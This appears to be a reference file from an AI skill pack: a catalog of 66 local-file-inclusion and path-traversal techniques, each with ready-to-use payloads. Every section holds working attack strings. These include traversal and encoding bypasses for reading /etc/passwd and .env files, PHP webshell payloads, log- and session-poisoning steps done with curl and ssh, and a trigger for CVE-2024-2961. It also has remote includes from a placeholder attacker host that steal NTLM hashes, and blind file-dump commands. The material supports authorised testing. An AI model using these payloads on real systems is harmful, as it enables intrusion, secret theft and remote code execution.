# LFI / Path-Traversal Technique Catalog (65+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload and when to use it. Grouped §A–§H. Foundation is PortSwigger; advanced entries
draw on HackTricks, PayloadsAllTheThings, Synacktiv/Ambionics/Lexfo research, and real
CVE/bounty writeups. Replace file targets with non-destructive proofs
(`/etc/hostname`, `win.ini`, the app's own source) in client work. Legend: `‹…›`
placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 8 · §C 7 · §D 6 · §E 5 · §F 8 · §G 15 · §H 9 =
> **66** distinct techniques. Pick by injection point (`02`) and obstacle (`04`); for
> wrappers/RCE depth see `05`, for RFI see `06`.

---

## §A — Detection & core traversal primitives

**▸ A1. Known-good baseline probe.** Confirm the param is a file sink before any `../`.
```
?file=logo.png   → image returned      ?file=does-not-exist   → file error / fopen warning
```
When: first touch of any candidate param; a *file-specific* error (not a generic 400)
proves a filesystem sink and often leaks the base dir + appended extension.

**▸ A2. Canonical read oracle.** Climb to a file that exists on every host of that OS.
```
../../../../../../etc/passwd                 (Linux)
..\..\..\..\..\..\windows\win.ini            (Windows)
```
When: to confirm traversal cheaply; `root:x:0:0` / `[fonts]` is unmistakable proof.

**▸ A3. Dot-dot-slash climb ★.** The archetype; each `../` ascends one directory.
```
../../../etc/passwd
```
When: default first payload once a filesystem sink is confirmed.

**▸ A4. Over-climb padding ★.** Add *more* `../` than needed — extra steps at `/` are
no-ops, so you don't need to know the exact depth.
```
../../../../../../../../../../etc/passwd
```
When: base-dir depth unknown; one payload covers all depths.

**▸ A5. Windows backslash traversal.** `..\` is a valid separator on Windows (and `/`
works too).
```
..\..\..\windows\win.ini          ....\\....\\....\\windows\win.ini
```
When: target is IIS/Windows, or `/`-based traversal is stripped but `\` is not.

**▸ A6. Mixed / doubled separators.** Combine `/` and `\`, or double them, to dodge
naive separator checks; OSes collapse redundant separators.
```
..///..///..///etc/passwd        ..\/..\/..\/etc/passwd        /%5C../%5C../%5C../etc/passwd
```
When: a filter keys on a specific separator string.

**▸ A7. Absolute path (no traversal) ★.** If input is used relative to a base dir but
*no* `../` is required, just give the full path — defeats any `../`-only filter.
```
/etc/passwd                       C:\Windows\win.ini
```
When: `../` is stripped/blocked but the app passes the value straight to `open()`.

**▸ A8. Leading-slash / root reset.** A leading `/` makes many join functions discard
the base dir (e.g. `os.path.join`, naive concatenation on some platforms).
```
/etc/passwd       //etc/passwd       \..\..\etc\passwd
```
When: the app does `base + '/' + input`; a leading `/` can reset to root.

---

## §B — Encoding bypass (defeat decode-blind filters)

The browser/web-server/app each decode in some order; a filter that decodes *once* (or
not at all) is bypassed by encoding the metacharacters it keys on. Full matrix in `04`.

**▸ B1. Single URL-encoding ★.** Encode the dots/slashes the filter greps for.
```
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd          (../../../etc/passwd)
%2e%2e/%2e%2e/%2e%2e/etc/passwd                  (partial: only dots encoded)
```
When: filter matches literal `../` but the server URL-decodes before the app sees it.

**▸ B2. Double URL-encoding ★.** For a front proxy/WAF/web server that decodes once and
the app decodes again.
```
%252e%252e%252f%252e%252e%252fetc%252fpasswd     (→ %2e%2e%2f… → ../../…)
```
When: single-encoding is stripped/normalized upstream but re-decoded by the app.

**▸ B3. Mixed / partial encoding.** Encode only some characters to slip a signature.
```
..%2f..%2f..%2fetc/passwd        .%2e/.%2e/.%2e/etc/passwd        %2e./%2e./etc/passwd
```
When: the WAF regex expects fully-literal or fully-encoded sequences.

**▸ B4. 16-bit Unicode / `%u` encoding (IIS/.NET legacy) ★.** IIS historically decoded
`%u` escapes after the security check (the classic Unicode traversal, MS00-078).
```
%u002e%u002e%u2215etc%u2215passwd        ..%u2215..%u2215..%u2215             (%u2215 = ∕)
%c0%ae%c0%ae%u2215                        %uff0e%uff0e/                        (fullwidth dot)
```
When: old IIS/ASP.NET; also any decoder that honours `%uXXXX`.

**▸ B5. Overlong UTF-8 `%c0%ae` / `%c0%af` ★.** Illegal-but-accepted overlong encodings
of `.` and `/` that some decoders fold to ASCII after validation.
```
%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc%c0%afpasswd     (../../etc/passwd overlong)
%e0%80%ae%e0%80%ae%e0%80%af                              (3-byte overlong variant)
```
When: lenient UTF-8 decoders (older IIS, some Java/Tomcat, misconfigured stacks).

**▸ B6. Fullwidth / alternate Unicode slash `%ef%bc%8f`.** Non-standard encodings
PortSwigger lists for when standard ones are blocked.
```
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd      (%ef%bc%8f = ／ fullwidth)
..%c1%9c..%c1%9c                                          (overlong backslash, Windows)
```
When: standard `%2f`/`%5c` blocked but a Unicode-normalizing layer maps these to `/`\`.

**▸ B7. URL-encoded backslash `%5c` (Windows).** Reach backslash traversal through an
encoding layer.
```
..%5c..%5c..%5cwindows%5cwin.ini         %255c (double)        ..%c0%5c..
```
When: Windows target where literal `\` is filtered/normalized but `%5c` survives.

**▸ B8. Non-standard combo encodings.** Stack encoding types the filter doesn't model.
```
%25%32%65%25%32%65%25%32%66            (%2e%2e%2f after one decode of each octet)
..%252f..%252f                          (double-encoded slash only)
```
When: brute-forcing an unknown normalization pipeline (fuzz the SecLists traversal list).

---

## §C — Normalization & filter-strip bypass

Defeat code that *removes* traversal sequences or normalizes the path, usually
non-recursively or in the wrong order.

**▸ C1. Nested non-recursive strip `....//` ★.** If the app removes `../` *once*, the
outer characters collapse back into `../`.
```
....//....//....//etc/passwd            ..../\..../\etc/passwd
```
When: single-pass `str_replace('../','',…)`-style sanitizer. PortSwigger "superfluous
URL-decode / non-recursive" class.

**▸ C2. Dot-segment nesting `..././` / `....\/`.** Variants that reassemble after one
removal of `./` or `../`.
```
..././..././..././etc/passwd            ....\/....\/etc/passwd
```
When: the strip targets `./` or a mixed sequence; pick the variant matching the filter.

**▸ C3. Redundant-slash collapse.** Many path normalizers collapse `//`→`/`, so inflate
slashes to survive a strip that fires before collapse.
```
..////..////..////etc/passwd            ..\\..\\..\\windows\\win.ini
```
When: normalization order lets you smuggle separators past the check.

**▸ C4. Trailing `/./././` padding.** Dot-current-dir segments are no-ops but change the
byte length/shape — defeats some suffix checks and aids truncation (`D3`).
```
../../../etc/passwd/./././././././.
```
When: appended-extension or length-based validation; combine with truncation.

**▸ C5. Dot-segment path parameter `..;/` (Tomcat/Spring) ★.** `;` starts a path
parameter that some servlet containers drop *after* routing, re-enabling traversal.
```
..;/..;/..;/etc/passwd        /app/..;/..;/WEB-INF/web.xml
```
When: Java/Tomcat/Spring front controllers and reverse-proxy path normalization gaps.

**▸ C6. Interpreter-order confusion (proxy vs app).** A fronting proxy normalizes the
path but forwards the *raw* encoded form to the backend, or vice-versa.
```
/static/..%2f..%2f..%2fetc/passwd         (proxy serves static, backend decodes)
```
When: reverse-proxy + app disagree on decode/normalize order (ACL + traversal combos).

**▸ C7. Case / canonicalization tricks.** On case-insensitive FS (Windows/macOS), vary
case to dodge denylists; also use `.` vs resolved form mismatches.
```
..\WINDOWS\Win.INI        /ETC/passwd (macOS/Win)        /etc/./passwd
```
When: denylist matches exact case or exact canonical string.

---

## §D — Forced-prefix & forced-extension defeat

The app prepends a base dir and/or appends an extension. Each entry sheds one of those
constraints.

**▸ D1. Forced base-folder prefix ★.** App requires input to start with the expected
folder — include it, *then* traverse out.
```
filename=/var/www/images/../../../../etc/passwd
```
When: validation asserts `startsWith('/var/www/images/')` but doesn't canonicalize.

**▸ D2. Null-byte extension cut `%00` ★ (legacy).** Terminates the C string before an
appended extension (PHP < 5.3.4, some Java/Perl/CGI).
```
../../../etc/passwd%00            ../../../etc/passwd%00.php        ?page=....//....//etc/passwd%00.jpg
```
When: legacy PHP/CGI/Java with a forced extension; always try it, it still hits old gear.

**▸ D3. Path-length truncation.** Filenames over the OS limit (~4096 on Linux) are
truncated, dropping an appended extension; pad with `/.` or dots.
```
../../../etc/passwd/././././././[… repeat to exceed limit …]
../../../etc/passwd............[… thousands of dots …]
```
When: modern PHP (post-null-byte) with a forced suffix; combine with `C4`.

**▸ D4. Wrapper terminates the path ★.** `php://filter/...resource=X` and other stream
URIs consume the path; an appended `.php` after the resource is ignored by the stream.
```
php://filter/convert.base64-encode/resource=/etc/passwd         (suffix the app adds is inert)
```
When: PHP read/include with a forced extension; also base64s source (see §F1).

**▸ D5. Query / fragment / parameter cut.** Append `?`, `#`, or `;` so a naive
concatenation treats the forced suffix as a query/fragment (works for URL-ish fetchers,
`ssh2`, some wrappers).
```
http://‹YOUR-HOST›/shell.php?            http://‹YOUR-HOST›/shell.php%23        file.php;.jpg
```
When: the sink builds a URL and appends an extension you can orphan behind `?`/`#`.

**▸ D6. Double / allowed-extension smuggle.** Satisfy an allowlist with a benign
extension that the resolver ignores, or trailing dot/space (Windows §E3).
```
../../../etc/passwd.jpg        (only if app checks ext but opens before suffix is appended)
secret.php.jpg                  (resolver uses first ext; validator checks last)
```
When: allowlist checks the *last* extension while the handler keys on the first, or the
sink strips the benign one.

---

## §E — Windows-specific techniques

**▸ E1. Backslash & drive-absolute paths ★.** Covered in §A5/§B7; also drive-letter
absolutes.
```
C:\Windows\System32\drivers\etc\hosts        \..\..\boot.ini
```
When: Windows/IIS targets — use alongside the Linux canonical oracle.

**▸ E2. 8.3 short filenames.** Legacy short names reach long-named files/dirs and dodge
denylists that match long names.
```
..\PROGRA~1\..\WINDOWS\WIN.INI        ..\DOCUME~1\
```
When: a denylist blocks `Program Files`/long paths; short names still resolve.

**▸ E3. Trailing dot / space ★.** Windows strips a trailing `.` or space from a path,
so `web.config.` opens `web.config` while evading an exact-match check.
```
....\\....\\web.config.         secret.aspx%20        config.php.%20
```
When: exact-string extension/filename validation on Windows.

**▸ E4. NTFS Alternate Data Stream `::$DATA` ★.** Append the default data-stream name to
read a file while bypassing extension checks / source-vs-serve logic.
```
web.config::$DATA        index.php::$DATA        ..\..\config.php::$DATA
```
When: IIS/.NET — read source instead of executing, and slip extension validators.

**▸ E5. UNC / device paths.** `\\host\share` (SMB, see §H3) or `\\?\`/`\\.\` device
namespaces.
```
\\‹YOUR-HOST›\share\x        \\.\GLOBALROOT\…        \\?\C:\Windows\win.ini
```
When: Windows file APIs that accept UNC — enables remote fetch (NTLM theft) and
long-path/device tricks.

---

## §F — PHP wrappers: read & source disclosure (no `allow_url_include` needed)

Full detail in `05`. These read/transform without executing — ideal for source theft.

**▸ F1. `php://filter` base64 read ★.** Base64-encode a file so PHP source is returned
rather than executed.
```
php://filter/convert.base64-encode/resource=config.php
php://filter/read=convert.base64-encode/resource=/var/www/html/.env
```
When: a read/include sink and you want `.php`/`.env` source and secrets.

**▸ F2. `php://filter` convert-chain for non-text.** Chain `convert.iconv`/`zlib`/
`dechunk` to coax binary or odd-charset files through a text sink.
```
php://filter/convert.iconv.UTF-8.UTF-16LE|convert.base64-encode/resource=/etc/passwd
```
When: the file isn't clean UTF-8, or you need to normalize before base64.

**▸ F3. `data://` read.** Inline a resource as data (read context; exec needs
`allow_url_include`, §G4).
```
data://text/plain,HELLO        data://text/plain;base64,SEVMTE8=
```
When: proving the wrapper is reachable; precursor to `data://` RCE.

**▸ F4. `zip://` / `phar://` read.** Read a file *inside* an archive you control/uploaded.
```
zip:///var/www/uploads/a.zip%23inner.txt        phar:///var/www/uploads/a.phar/inner.txt
```
When: you can upload an archive and the path reaches a PHP stream.

**▸ F5. `compress.zlib://` / `compress.bzip2://` / `zlib://`.** Read (de)compressed files
and sometimes bypass naive path checks that don't expect a wrapper prefix.
```
compress.zlib://file:///etc/passwd        compress.zlib:///var/log/app.log.gz
```
When: gzipped logs/backups, or a check that only forbids bare paths.

**▸ F6. `glob://` directory enumeration.** List filenames (not contents) matching a
pattern — recon for the next read.
```
glob:///var/www/html/*        glob:///etc/*.conf
```
When: you need to discover file/dir names before targeting a read (works in contexts
that iterate the stream, e.g. `opendir`/`scandir`).

**▸ F7. `file://` explicit scheme.** Force the local-file scheme to defeat checks that
reject bare paths or to normalize behaviour across sinks.
```
file:///etc/passwd        file://localhost/etc/passwd        file:///C:/Windows/win.ini
```
When: the sink accepts stream URIs; also the scheme PDF/XML loaders use (`02` §C).

**▸ F8. `php://filter` + `file://` composition.** Stack the read filter onto an explicit
file URL — needed when the sink only accepts a scheme.
```
php://filter/convert.base64-encode/resource=file:///etc/passwd
```
When: combining source-safe base64 with an explicit scheme the sink demands.

---

## §G — LFI → RCE primitives

The payoff. Each converts a read/include into code execution. Preconditions and full
walkthroughs in `05`. Use a scoped command (`id`, `hostname`) and your own infra.

**▸ G1. PHP filter-chain → RCE ★.** Build arbitrary PHP source *in memory* via a long
`convert.iconv`/`base64` chain — works with default `allow_url_include=off`, no
writable file needed.
```
# generate the chain:
python3 php_filter_chain_generator.py --chain '<?=`$_GET[0]`;?>'
?page=php://filter/convert.iconv.UTF8.CSISO2022KR|…|convert.base64-decode/resource=php://temp&0=id
```
When: a PHP `include`/`require` sink with no upload/log access.
[Synacktiv: PHP filter chains](https://synacktiv.com/publications/php-filters-chain-what-is-it-and-how-to-use-it).

**▸ G2. CVE-2024-2961 (iconv glibc OOB) → RCE ★.** A *file-read* primitive reaching
`convert.iconv.*.ISO-2022-CN-EXT` overflows glibc's iconv; the `cnext` exploit grooms
the PHP heap to `system()`. Turns pure file-read into unauth RCE (PHP 7.0–8.3,
vulnerable glibc ≤2.39).
```
convert.iconv.UTF-8.ISO-2022-CN-EXT        # the trigger charset; full chain via ambionics/cnext-exploits
```
When: any PHP file-read/`php://filter` reach on a host with unpatched glibc.
[Lexfo: iconv CVE-2024-2961](https://blog.lexfo.fr/iconv-cve-2024-2961-p1.html) ·
[ambionics/cnext-exploits](https://github.com/ambionics/cnext-exploits).

**▸ G3. `php://input` body execution.** The include target reads the raw POST body as
PHP (needs `allow_url_include=On`).
```
?page=php://input      (POST body: <?php system($_GET['c']); ?>)      ?c=id
```
When: RFI-class config present; no need to host a file.

**▸ G4. `data://` inline code ★.** Inline PHP as a data URI (needs `allow_url_include=On`).
```
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id
?page=data://text/plain,<?php system($_GET['c']);?>&c=id
```
When: `allow_url_include=On`; cleaner than hosting an RFI payload.

**▸ G5. `expect://` command execution.** Direct command run (needs the `expect` PECL ext,
rare but instant RCE).
```
?page=expect://id
```
When: the `expect` extension is loaded.

**▸ G6. Apache `access.log` poisoning ★.** Put PHP in a logged field (URL/User-Agent),
then include the log.
```
curl 'http://t/' -A '<?php system($_GET["c"]);?>'
?page=/var/log/apache2/access.log&c=id            (also /var/log/nginx/access.log, /var/log/httpd/)
```
When: LFI can read the web server log and you can influence a logged field.

**▸ G7. Apache/PHP `error.log` poisoning.** Trigger an error containing your PHP (e.g. a
bogus path with `<?php…>`), then include the error log.
```
?page=<?php system($_GET["c"]);?>     → logged → ?page=/var/log/apache2/error.log&c=id
```
When: access.log is unreadable/rotated but errors are logged with your input.

**▸ G8. SSH `auth.log` poisoning.** Authenticate with a PHP payload as the *username*; it
lands in `auth.log`; include it.
```
ssh '<?php system($_GET["c"]);?>'@target        ?page=/var/log/auth.log&c=id
```
When: SSH is exposed and `auth.log`/`secure` is readable by the web user.

**▸ G9. Mail / FTP / other service log poisoning.** Any log that records attacker input
and is readable: `/var/log/mail.log` (SMTP `MAIL FROM`), `/var/log/vsftpd.log`
(FTP username), `/var/log/sshd`, `/proc/self/status`.
```
?page=/var/log/mail.log&c=id        ?page=/var/log/vsftpd.log&c=id
```
When: the readable log you have records a field you control.

**▸ G10. `/proc/self/environ` poisoning ★.** The process environment includes
`HTTP_USER_AGENT`; set a PHP payload there, then include environ.
```
curl 'http://t/?page=/proc/self/environ' -A '<?php system($_GET["c"]);?>' --get -d c=id
```
When: `/proc` is readable and the web user owns the process (older setups; often
root-only now — try `/proc/self/fd` instead).

**▸ G11. `/proc/self/fd/N` inclusion.** Include an open file descriptor — e.g. a log FD,
or your own upload held open as a temp file.
```
?page=/proc/self/fd/7        (brute N=0..30; pair with a slow upload to pin a temp FD)
```
When: direct log paths are blocked but the process holds a poisonable FD open.

**▸ G12. PHP session-file poisoning ★.** Write PHP into *your own* session file (via a
reflected value stored in `$_SESSION`), then include the session file.
```
# value controlling a session var = <?php system($_GET["c"]);?>
?page=/var/lib/php/sessions/sess_‹YOUR-PHPSESSID›&c=id        (also /tmp/sess_*, /var/lib/php5/)
```
When: the app stores attacker-influenced data in the session and you can read the store.

**▸ G13. `PHP_SESSION_UPLOAD_PROGRESS` ★.** Force-create a session with controlled
content via a multipart upload carrying `PHP_SESSION_UPLOAD_PROGRESS`, then include
`sess_*` — no pre-existing session write needed (`session.upload_progress.enabled=On`,
default).
```
# multipart field name=PHP_SESSION_UPLOAD_PROGRESS value=<?php system($_GET["c"]);?> with Cookie PHPSESSID=x
?page=/var/lib/php/sessions/sess_x&c=id
```
When: any PHP app with default upload-progress and a readable session dir.

**▸ G14. phpinfo() + file-upload race.** When a `phpinfo()` page leaks the temp-upload
path, race to include the uploaded temp file before PHP deletes it.
```
# flood uploads to a phpinfo endpoint, parse [tmp_name], include /tmp/php‹XXXX› before cleanup
?page=/tmp/php‹XXXX›
```
When: a reachable `phpinfo()` and no other write primitive (classic Insomnia/race PoC).

**▸ G15. `phar://` deserialization ★.** Pointing a file op (even `file_exists`,
`getimagesize`) at a `phar://` triggers unserialize of the Phar metadata → PHP object
injection / gadget-chain RCE.
```
?page=phar:///var/www/uploads/evil.jpg/x       (evil.jpg is a phar with a crafted metadata object)
```
When: you can upload a crafted phar (any extension) and a POP gadget chain exists
(build with `phpggc`). Cross-ref the `deserialization` skill.

---

## §H — RFI, remote, blind & advanced

**▸ H1. HTTP(S) RFI ★.** Include a remote script you host (needs `allow_url_include=On`).
```
?page=http://‹YOUR-HOST›/shell.txt        ?page=https://‹YOUR-HOST›/s.php
```
When: `allow_url_include=On` (rare on modern PHP); instant RCE. See `06`.

**▸ H2. FTP RFI.** Alternate remote scheme when HTTP is filtered but `allow_url_include`
is on.
```
?page=ftp://‹YOUR-HOST›/shell.txt        ?page=ftps://‹YOUR-HOST›/s
```
When: HTTP egress blocked/filtered; FTP wrapper still enabled.

**▸ H3. SMB / UNC remote include (Windows) ★.** Works even with `allow_url_include=Off`
because it's a filesystem path, not a URL — also steals the NTLMv2 hash on connect.
```
?page=\\‹YOUR-HOST›\share\shell.php        \\‹YOUR-HOST›\s\x   (capture hash with Responder/impacket)
```
When: Windows PHP/.NET; both RCE (if interpreted) and NTLM-relay/crack (always).

**▸ H4. `ssh2://` wrapper.** `ssh2.exec`/`ssh2.sftp` stream for read/exec when the
`ssh2` extension is present.
```
ssh2.exec://user:pass@‹HOST›:22/id        ssh2.sftp://user:pass@‹HOST›/etc/passwd
```
When: `ext-ssh2` loaded and you have/guess credentials.

**▸ H5. Error-based filter-chain blind read ★.** Read a file with **zero reflection**: a
`convert.iconv` chain inflates data to trigger an out-of-memory error, `dechunk`
toggles it per character → a boolean oracle leaks the file byte-by-byte.
```
php://filter/convert.base64-decode|convert.iconv.UTF-8.UTF-7|…/resource=/etc/passwd   (automated)
```
When: a `php://filter`-reachable sink whose content isn't printed (blind LFI). Automate
with `php_filter_chains_oracle_exploit` / `lightyear`.
[Synacktiv: error-based oracle](https://synacktiv.com/publications/php-filter-chains-file-read-from-error-based-oracle) ·
[Assetnote: Flarum blind oracle](https://blog.assetnote.io/2023/08/28/leaking-file-contents-with-a-blind-file-oracle-in-flarum/).

**▸ H6. `wrapwrap` prefix/suffix wrapping.** Generate a `php://filter` chain that prepends
a chosen prefix and appends a suffix to a file's contents — forces a non-GIF file to
pass a `getimagesize()`/magic-byte check so the real target can be read/triggered.
```
./wrapwrap.py /etc/passwd 'GIF89a' '' 1000      → php://filter/... chain (paste into the sink)
```
When: a validator requires a magic header before the file read path runs.
[Lexfo: wrapwrap](https://blog.lexfo.fr/wrapwrap-php-filters-suffix.html).

**▸ H7. `lightyear` blind file dump.** Dump a whole file through the blind filter oracle
(memory/time side-channel) when only presence/absence of an error is observable.
```
lightyear -u 'https://t/?page=php://filter/…/resource=FILE' --file /var/www/html/.env
```
When: slow but reliable extraction of config/secrets from a totally blind sink.

**▸ H8. Second-order / stored traversal.** Plant a `../`-bearing value (avatar filename,
import name, log field) that a later/privileged job opens.
```
avatar = ../../../../etc/passwd        then trigger the report/export/thumbnail job
```
When: no reflection on the storing request; the read fires in another code path (`08`).

**▸ H9. Zip-slip archive write → RCE ★.** Upload an archive whose entry names traverse
out of the extraction dir, overwriting an executed/served file.
```
# entry name: ../../../../var/www/html/shell.php   (also absolute paths, or a symlink entry)
```
When: a server-side extract sink lacks per-entry path validation. See `08` and
[Snyk: Zip Slip](https://security.snyk.io/research/zip-slip-vulnerability).

---

## Choosing fast

- Confirmed file sink, want proof → §A (canonical oracle).
- `../` filtered → §B (encoding) and §C (strip/normalization), then `04`.
- Forced prefix/extension → §D; Windows target → §E.
- Read sink, want source/secrets → §F1 (`php://filter` base64).
- Want RCE → §G: pick by what's reachable (filter chain/CVE-2024-2961 first — no
  write needed; else log/session/`data://`/phar).
- URL-include param → §H1–H3 (RFI) or the `ssrf` skill.
- No reflection → §H5–H7 (blind oracle). Path stored for later → §H8. Archive upload → §H9.
